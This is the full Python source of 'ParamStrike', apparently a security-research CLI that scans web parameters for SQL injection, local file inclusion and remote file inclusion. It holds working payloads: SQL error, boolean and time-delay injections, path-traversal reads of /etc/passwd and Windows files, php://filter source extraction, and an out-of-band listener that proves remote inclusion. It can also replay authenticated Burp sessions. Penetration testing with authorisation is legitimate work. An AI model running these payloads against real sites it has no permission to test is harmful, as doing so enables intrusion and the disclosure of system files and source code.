"""ParamStrike — evidence-backed LFI/RFI/SQLi parameter testing.

Philosophy: a vulnerability is only reported with a proof:
  SQLi  -> database error reflected, true/false differential, or measured delay
  LFI   -> real file content extracted from the target
  RFI   -> out-of-band callback received on the built-in listener
"""
from __future__ import annotations

import asyncio
import difflib
import http.server
import json
import re
import socket
import threading
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Annotated

import httpx
import typer
from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from rich.text import Text

app = typer.Typer(help="Evidence-backed LFI, RFI and SQLi parameter testing.", no_args_is_help=True)
console = Console()

BANNER_LINES = [
    r"  ___                              _   _  __ _",
    r" | _ \__ _ _ _  __ _ _ __  ___ __| |_(_)/ _(_)_ _",
    " |  _/ _` | ' \\/ _` | '  \\/ -_|_</ / |  _| | ' \\",
    r" |_| \__,_|_||_\__, |_|_|_\___/__/_\_\_|_| |_|_||_|",
    r"               |___/",
]
BANNER_SUB = ['Evidence-backed param attacks', 'AraizCorp Security Research', 'Part of RedHarpoon (private) - https://github.com/araizcorp']
_BANNER_COLORS = ["bright_red", "red", "dark_orange", "gold1", "yellow"]


def _print_banner() -> None:
    for line, color in zip(BANNER_LINES, _BANNER_COLORS):
        console.print(Text(line, style=f"bold {color}"))
    console.print(Text("  " + BANNER_SUB[0], style="bold cyan"))
    console.print(Text("  " + BANNER_SUB[1], style="bold white"))
    console.print(Text("  " + BANNER_SUB[2], style="dim italic"))

SQL_ERRORS = [
    (r"SQL syntax.*MySQL", "MySQL"), (r"Warning.*mysql_", "MySQL"),
    (r"MySQLSyntaxErrorException", "MySQL"), (r"valid MySQL result", "MySQL"),
    (r"PgSqlException|PostgreSQL.*ERROR|psycopg2", "PostgreSQL"),
    (r"ORA-[0-9]{4,5}", "Oracle"), (r"Oracle error", "Oracle"),
    (r"Microsoft SQL Server|SqlException|System\.Data\.SqlClient", "MSSQL"),
    (r"SQLite3?::Exception|sqlite3?\.OperationalError|unrecognized token", "SQLite"),
    (r"Sybase message", "Sybase"), (r"DB2 SQL error", "DB2"),
]

SQL_ERROR_PAYLOADS = ["'", "\"", "')", "';-- ", "' OR '1'='1", "' AND extractvalue(1,concat(0x7e,version()))-- "]
BOOLEAN_PAIRS = [
    ("' AND '1'='1", "' AND '1'='2"),
    (" AND 1=1", " AND 1=2"),
    ("' OR '1'='1'-- ", "' OR '1'='2'-- "),
]
TIME_PAYLOADS = [
    ("' AND SLEEP({t})-- ", ["MySQL", "MariaDB"]),
    (" AND (SELECT pg_sleep({t}))-- ", ["PostgreSQL"]),
    ("'; WAITFOR DELAY '0:0:{t}'-- ", ["MSSQL"]),
    ("' OR (SELECT 1 FROM (SELECT(SLEEP({t})))a)-- ", ["MySQL", "MariaDB"]),
]

LFI_PAYLOADS = [
    "../../../../../../etc/passwd", "../../../../etc/passwd", "/etc/passwd",
    "..\\..\\..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "C:\\windows\\system32\\drivers\\etc\\hosts", "../../../../../../boot.ini",
    "php://filter/convert.base64-encode/resource=index",
    "php://filter/convert.base64-encode/resource=index.php",
]
LFI_PROOFS = [
    (r"root:.*:0:0:", "/etc/passwd (root entry)"),
    (r"\[boot loader\]", "boot.ini"),
    (r"# Copyright \(c\) 1993-2009 Microsoft Corp", "Windows hosts file"),
    (r"127\.0\.0\.1\s+localhost", "hosts file mapping"),
]


@dataclass
class Finding:
    vuln: str
    parameter: str
    payload: str
    proof: str
    proof_type: str
    severity: str = "HIGH"
    extra: dict = field(default_factory=dict)


def _local_ip() -> str:
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("10.255.255.255", 1))
        return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"
    finally:
        s.close()


class OobListener:
    """Embedded HTTP listener: any incoming request is RFI proof."""

    def __init__(self, port: int):
        self.port = port
        self.hits: list[str] = []
        self._server: http.server.ThreadingHTTPServer | None = None

    def start(self) -> None:
        listener = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self):  # noqa: N802
                listener.hits.append(f"{self.client_address[0]} {self.path}")
                self.send_response(200)
                self.send_header("Content-Type", "text/plain")
                self.end_headers()
                self.wfile.write(b"ParamStrike OOB canary")

            def log_message(self, *args):
                pass

        self._server = http.server.ThreadingHTTPServer(("0.0.0.0", self.port), Handler)
        threading.Thread(target=self._server.serve_forever, daemon=True).start()

    def stop(self) -> None:
        if self._server:
            self._server.shutdown()

    def wait_for_hit(self, timeout: float) -> str | None:
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.hits:
                return self.hits[0]
            time.sleep(0.2)
        return None


def _build_url(url: str, param: str, value: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
    replaced = False
    out = []
    for k, v in pairs:
        if k == param:
            out.append((k, value)); replaced = True
        else:
            out.append((k, v))
    if not replaced:
        out.append((param, value))
    return urllib.parse.urlunsplit(parsed._replace(query=urllib.parse.urlencode(out)))


@dataclass
class RawRequest:
    """Parsed Burp-style raw HTTP request file (sqlmap -r equivalent)."""
    method: str
    url: str
    headers: dict
    body: dict | None          # parsed urlencoded form (POST)
    query_params: list[str]
    body_params: list[str]


def parse_burp_file(path: str, https: bool = False) -> RawRequest:
    text = open(path, encoding="utf-8", errors="replace").read()
    # Burp "Copy to file" uses CRLF; normalize before splitting (body may lack a
    # trailing blank line in GET captures)
    text = text.replace("\r\n", "\n").replace("\r", "\n")
    if "\n\n" in text:
        head, _, body_text = text.partition("\n\n")
    else:
        head, body_text = text, ""
    lines = head.split("\n")
    method, target, *_ = lines[0].split(" ")
    headers: dict[str, str] = {}
    for line in lines[1:]:
        if ":" in line:
            k, v = line.split(":", 1)
            headers[k.strip()] = v.strip()
    host = headers.pop("Host", "")
    headers.pop("Content-Length", None)
    scheme = "https" if https or headers.get("X-Forwarded-Proto") == "https" else "http"
    url = f"{scheme}://{host}{target}"
    parsed = urllib.parse.urlsplit(url)
    query_params = [k for k, _ in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)]
    body: dict | None = None
    body_params: list[str] = []
    if method.upper() == "POST" and body_text.strip():
        body = dict(urllib.parse.parse_qsl(body_text.strip(), keep_blank_values=True))
        body_params = list(body.keys())
    return RawRequest(method.upper(), url, headers, body, query_params, body_params)


async def _fetch(client: httpx.AsyncClient, url: str, method: str, data: dict | None,
                 param: str, value: str, timeout: float,
                 headers: dict | None = None) -> tuple[httpx.Response, float]:
    if method == "POST" and data is not None:
        body = dict(data); body[param] = value
        t0 = time.perf_counter()
        resp = await client.request(method, url, data=body, headers=headers)
        return resp, time.perf_counter() - t0
    target = _build_url(url, param, value)
    t0 = time.perf_counter()
    resp = await client.request(method, target, headers=headers)
    return resp, time.perf_counter() - t0


def _similarity(a: str, b: str) -> float:
    return difflib.SequenceMatcher(None, a, b).ratio()


async def test_sqli(client, method, url, data, param, timeout, delay_threshold, headers=None) -> list[Finding]:
    findings = []
    baseline: tuple[str, int] | None = None

    for payload in SQL_ERROR_PAYLOADS:
        try:
            resp, _ = await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            continue
        body = resp.text
        for pattern, engine in SQL_ERRORS:
            m = re.search(pattern, body, re.I | re.S)
            if m:
                snippet = body[max(0, m.start() - 60):m.end() + 60].replace("\n", " ")
                findings.append(Finding(
                    "SQLi (error-based)", param, payload,
                    f"[{engine}] {m.group(0)[:120]}", "database error",
                    extra={"engine": engine, "snippet": snippet},
                ))
                break
        if baseline is None and resp.status_code < 500:
            baseline = (body, resp.status_code)

    if baseline:
        for true_p, false_p in BOOLEAN_PAIRS:
            try:
                r_true, _ = await _fetch(client, url, method, data, param, true_p, timeout, headers=headers)
                r_false, _ = await _fetch(client, url, method, data, param, false_p, timeout, headers=headers)
            except httpx.HTTPError:
                continue
            if r_true.status_code == 500 or r_false.status_code == 500:
                continue
            sim = _similarity(r_true.text, r_false.text)
            len_ratio = min(len(r_true.text), len(r_false.text)) / max(len(r_true.text), len(r_false.text), 1)
            if sim < 0.85 and len_ratio < 0.9:
                findings.append(Finding(
                    "SQLi (boolean-based)", param, f"TRUE={true_p!r} FALSE={false_p!r}",
                    f"responses differ (similarity {sim:.0%}, length ratio {len_ratio:.0%})",
                    "differential",
                    extra={"true_len": len(r_true.text), "false_len": len(r_false.text)},
                ))
                break

    for template, engines in TIME_PAYLOADS:
        payload = template.format(t=int(delay_threshold))
        try:
            resp, elapsed = await _fetch(client, url, method, data, param, payload, timeout + delay_threshold + 3, headers=headers)
        except httpx.HTTPError:
            continue
        if elapsed >= delay_threshold * 0.9:
            findings.append(Finding(
                "SQLi (time-based)", param, payload,
                f"response delayed {elapsed:.1f}s (>= {delay_threshold}s)",
                "timing", extra={"engine_hint": "/".join(engines)},
            ))
            break
    return findings


async def test_lfi(client, method, url, data, param, timeout, headers=None) -> list[Finding]:
    findings = []
    seen_proofs: set[str] = set()
    for payload in LFI_PAYLOADS:
        try:
            resp, _ = await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            continue
        body = resp.text
        for pattern, label in LFI_PROOFS:
            m = re.search(pattern, body, re.I)
            if m and label not in seen_proofs:
                snippet = body[max(0, m.start() - 40):m.end() + 80].replace("\n", " ")
                findings.append(Finding(
                    "LFI", param, payload,
                    f"{label}: {snippet[:160]}", "file content",
                ))
                seen_proofs.add(label)
                break
        if payload.startswith("php://filter") and re.fullmatch(r"[A-Za-z0-9+/=\s]+", body.strip()[:200]):
            import base64
            raw = body.strip()
            decoded = ""
            try:
                decoded = base64.b64decode(raw).decode("utf-8", errors="replace")
            except Exception:
                pass
            if decoded and "<?" not in decoded[:200]:  # require plausible PHP source
                continue
            snippet = decoded[:300] if decoded else raw[:120]
            findings.append(Finding(
                "LFI (php://filter)", param, payload,
                f"decoded source extracted ({len(decoded)} chars):\n{snippet}", "file content",
                extra={"decoded_chars": len(decoded)},
            ))
    return findings


async def test_rfi(client, method, url, data, param, timeout, oob: OobListener | None,
                   public_host: str | None, headers=None) -> list[Finding]:
    if oob is None:
        return []
    findings = []
    canary = f"paramstrike_{int(time.time())}"
    oob_url = f"http://{public_host or _local_ip()}:{oob.port}/{canary}"
    payloads = [oob_url, f"{oob_url}#", f"{oob_url}?", f"//{oob_url.split('://')[1]}"]
    for payload in payloads:
        before = len(oob.hits)
        try:
            await _fetch(client, url, method, data, param, payload, timeout, headers=headers)
        except httpx.HTTPError:
            pass
        hit = oob.wait_for_hit(timeout=8)
        if hit and len(oob.hits) > before:
            findings.append(Finding(
                "RFI", param, payload,
                f"target fetched {hit} from our listener (out-of-band hit)",
                "OOB callback",
            ))
            break
    return findings


@app.callback(invoke_without_command=True)
def _main(ctx: typer.Context) -> None:
    """Evidence-backed LFI, RFI and SQLi parameter testing."""
    _print_banner()
    if ctx.invoked_subcommand is None:
        console.print(ctx.get_help())


@app.command()
def scan(
    url: Annotated[str | None, typer.Argument(help="Target URL containing the parameter (e.g. http://t/page.php?id=1)")] = None,
    request_file: Annotated[str | None, typer.Option("--request", "-r", help="Burp-style raw request file (sqlmap -r equivalent)")] = None,
    https: Annotated[bool, typer.Option("--https", help="Force https scheme when using -r (default: http)")] = False,
    param: Annotated[str | None, typer.Option("--param", "-p", help="Parameter to test (default: every parameter found)")] = None,
    data: Annotated[str | None, typer.Option("--data", "-d", help="POST body, e.g. 'user=1&pass=2' (switches to POST)")] = None,
    classes: Annotated[str, typer.Option("--classes", "-c", help="Comma list: sqli,lfi,rfi (default: all)")] = "sqli,lfi,rfi",
    timeout: Annotated[float, typer.Option("--timeout")] = 10.0,
    delay: Annotated[int, typer.Option("--delay", help="Seconds expected for time-based SQLi")] = 5,
    oob_port: Annotated[int, typer.Option("--oob-port", help="Port for the embedded RFI callback listener")] = 8888,
    public_host: Annotated[str | None, typer.Option("--public-host", help="Our reachable IP/host for RFI callbacks")] = None,
    proxy: Annotated[str | None, typer.Option("--proxy", help="e.g. http://127.0.0.1:8080")] = None,
    json_output: Annotated[str | None, typer.Option("--json")] = None,
) -> None:
    """Test a URL parameter for LFI, RFI and SQLi — only with proof.

    Supply the URL directly, or a Burp request file with -r (method, path, headers,
    cookies and body are preserved — including your authenticated session).
    """
    headers: dict | None = None
    raw: RawRequest | None = None
    if request_file:
        raw = parse_burp_file(request_file, https=https)
        url = raw.url
        method = raw.method
        body = raw.body
        headers = raw.headers
        found = raw.query_params + raw.body_params
        console.print(f"[dim]Loaded request: {method} {url} · headers: {len(headers)}[/dim]")
    else:
        if not url:
            console.print("[red]Provide a URL or use --request/-r with a Burp request file.[/red]")
            raise typer.Exit(1)
        method = "POST" if data else "GET"
        body = dict(urllib.parse.parse_qsl(data)) if data else None
        parsed = urllib.parse.urlsplit(url)
        found = [k for k, _ in urllib.parse.parse_qsl(parsed.query)]

    params = [param] if param else found
    if not params:
        console.print("[red]No parameter found to test. Use --param, a URL with query string, or a -r request with parameters.[/red]")
        raise typer.Exit(1)

    enabled = {c.strip().lower() for c in classes.split(",")}
    proxy_arg = proxy if proxy else None

    async def run() -> list[Finding]:
        findings: list[Finding] = []
        limits = httpx.Limits(max_connections=10)
        async with httpx.AsyncClient(verify=False, follow_redirects=False,
                                     proxy=proxy_arg, limits=limits) as client:
            for target_param in params:
                console.print(f"[cyan]·[/cyan] Testing parameter [bold]{target_param}[/bold] "
                              f"({method}) classes: {sorted(enabled)}")
                if "sqli" in enabled:
                    findings += await test_sqli(client, method, url, body, target_param,
                                                timeout, delay, headers=headers)
                if "lfi" in enabled:
                    findings += await test_lfi(client, method, url, body, target_param,
                                             timeout, headers=headers)
        return findings

    oob = None
    if "rfi" in enabled:
        oob = OobListener(oob_port)
        oob.start()
        console.print(f"[green][+] OOB listener on 0.0.0.0:{oob_port} "
                      f"(advertise http://{public_host or _local_ip()}:{oob_port}/)[/green]")

    loop_findings = asyncio.run(run())

    if "rfi" in enabled and oob is not None:
        async def rfi_run() -> list[Finding]:
            limits = httpx.Limits(max_connections=5)
            async with httpx.AsyncClient(verify=False, follow_redirects=False,
                                         proxy=proxy_arg, limits=limits) as client:
                out: list[Finding] = []
                for target_param in params:
                    out += await test_rfi(client, method, url, body, target_param, timeout,
                                          oob, public_host, headers=headers)
                return out
        loop_findings += asyncio.run(rfi_run())
        oob.stop()

    _report(loop_findings, url, method, params, json_output)


def _report(findings: list[Finding], url: str, method: str, params: list[str],
            json_output: str | None) -> None:
    if not findings:
        console.print("\n[green]No LFI/RFI/SQLi could be proven on the supplied parameter(s).[/green]")
        console.print("[dim]Absence of proof is not proof of absence — coverage is limited to the "
                      "built-in payload set.[/dim]")
        return
    table = Table("Vulnerability", "Param", "Payload", "Proof", "Severity")
    sev_color = {"CRITICAL": "bold red", "HIGH": "red", "MEDIUM": "yellow"}
    for f in findings:
        table.add_row(
            f"[red]{f.vuln}[/red]", f.parameter, f.payload[:60],
            f.proof[:90], f"[{sev_color.get(f.severity,'white')}]{f.severity}[/{sev_color.get(f.severity,'white')}]",
        )
    console.print("\n[bold]Confirmed vulnerabilities (evidence-backed)[/bold]")
    console.print(table)
    for f in findings:
        from rich.markup import escape
        console.print(Panel(
            f"[bold red]{escape(f.vuln)}[/bold red] on parameter [bold]{escape(f.parameter)}[/bold]\n"
            f"Payload: [cyan]{escape(f.payload)}[/cyan]\n"
            f"Proof ({escape(f.proof_type)}): [green]{escape(f.proof)}[/green]\n"
            + (f"Context: {escape(f.extra['snippet'])}" if "snippet" in f.extra else ""),
            title="PROOF", border_style="red",
        ))
    if json_output:
        with open(json_output, "w", encoding="utf-8") as fh:
            json.dump([f.__dict__ for f in findings], fh, indent=2, ensure_ascii=False)
        console.print(f"[dim]Findings written to {json_output}[/dim]")


if __name__ == "__main__":
    app()
